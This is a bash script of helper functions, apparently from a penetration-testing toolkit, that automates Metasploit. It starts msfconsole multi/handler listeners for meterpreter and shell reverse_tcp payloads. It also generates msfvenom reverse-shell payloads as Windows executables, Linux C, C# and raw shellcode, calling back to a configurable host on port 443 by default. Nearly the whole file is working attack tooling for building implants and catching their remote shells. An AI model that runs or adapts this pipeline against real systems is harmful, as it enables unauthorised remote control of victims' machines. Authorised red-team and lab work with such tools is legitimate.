#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")

set_msf_default_ports() {
    if [[ -z $host_ip ]]; then
        host_ip=$(get_host_ip)
    fi
    if [[ -z $host_port ]]; then
        host_port=443
    fi
}
start_msfconsole_meterpreter_listener() {
    echo "Starting Metasploit console..."
    set_msf_default_ports
    if ! pgrep -f "msfconsole" > /dev/null; then
        msfconsole -x "use exploit/multi/handler;set payload windows/meterpreter/reverse_tcp;set LHOST $host_ip;set LPORT $host_port;run;"
    fi
}

start_msfconsole_generic_listener() {
    echo "Starting Metasploit console..."
    if [[ -z $payload ]]; then
        payload=windows/shell/reverse_tcp
        echo "Payload not specified. Using default: $payload"
    fi
    set_msf_default_ports

    if ! pgrep -f "msfconsole" > /dev/null; then
        msfconsole -x "use exploit/multi/handler;set payload $payload;set LHOST $host_ip;set LPORT $host_port;run;"
    fi
}

start_msfconsole() {
    if ! pgrep -f "msfconsole" > /dev/null; then
        sudo msfconsole
    fi
}

start_msfconsole_rcfile() {
    echo "Starting Metasploit console with resource file..."
    if [[ -z $metasploit_rc_file ]]; then
        echo "Resource file not specified."
        return 1
    fi
    if ! pgrep -f "msfconsole" > /dev/null; then
        sudo msfconsole -r $metasploit_rc_file
    fi
}

prepare_msfvenom() {
    set_msf_default_ports
    if [[ -z $payload_output ]]; then
        payload_output="shellcode.bin"
        echo "Output file not specified. Using default: $payload_output"
    fi    
    if [[ -z $payload_platform ]]; then
        payload_platform="windows"
        echo "Payload platform not specified. Using default: $payload_platform"
    fi
    if [[ $payload_platform == "windows" ]] && [[ -z $payload_type ]]; then
        if [[ -z $target_architecture ]] || [[ "$target_architecture" == "x64" ]]; then
            payload_type="windows/x64/shell_reverse_tcp"
        elif [[ "$target_architecture" == "x86" ]] || [[ "$target_architecture" == "Any CPU" ]]; then
            payload_type="windows/shell_reverse_tcp"
        else
            echo "Invalid target architecture for Windows payload: $target_architecture"
            return 1
        fi        
    fi
    if [[ $payload_platform == "windows" ]] && [[ -z $payload_format ]]; then
        payload_format=exe
        echo "Payload format not specified. Using default: $payload_format"
    fi    
    if [[ $payload_platform == "linux" ]] && [[ -z $payload_type ]]; then
        if [[ -z $target_architecture ]] || [[ "$target_architecture" == "x64" ]]; then
            payload_type="linux/x64/shell_reverse_tcp"
        elif [[ "$target_architecture" == "x86" ]]; then
            payload_type="linux/shell_reverse_tcp"
        else
            echo "Invalid target architecture for Linux payload: $target_architecture"
            return 1
        fi
    fi
    if [[ $payload_platform == "linux" ]] && [[ -z $payload_format ]]; then
        payload_format=c
        echo "Payload format not specified. Using default: $payload_format"
    fi
    if [[ ! -z $payload_format ]]; then
        echo "Payload format specified: $payload_format"
    fi
}

generate_msfvenom_payload() {
    prepare_msfvenom
    local exitfunc_option=""
    if [[ ! -z $payload_exitfunc ]]; then
        exitfunc_option="EXITFUNC=$payload_exitfunc"
    fi
    local command="msfvenom -p $payload_type LHOST=$host_ip LPORT=$host_port -f $payload_format -o $payload_output $exitfunc_option"
    echo "Executing command: $command"
    eval $command >> $trail_log
}

create_msfvenom_csharp() {
    local payload_format="csharp"
    payload_output="shellcode.cs"
    generate_msfvenom_payload
}

create_msfvenom_raw() {
    local payload_format="raw"
    payload_output="shellcode.bin"
    generate_msfvenom_payload
}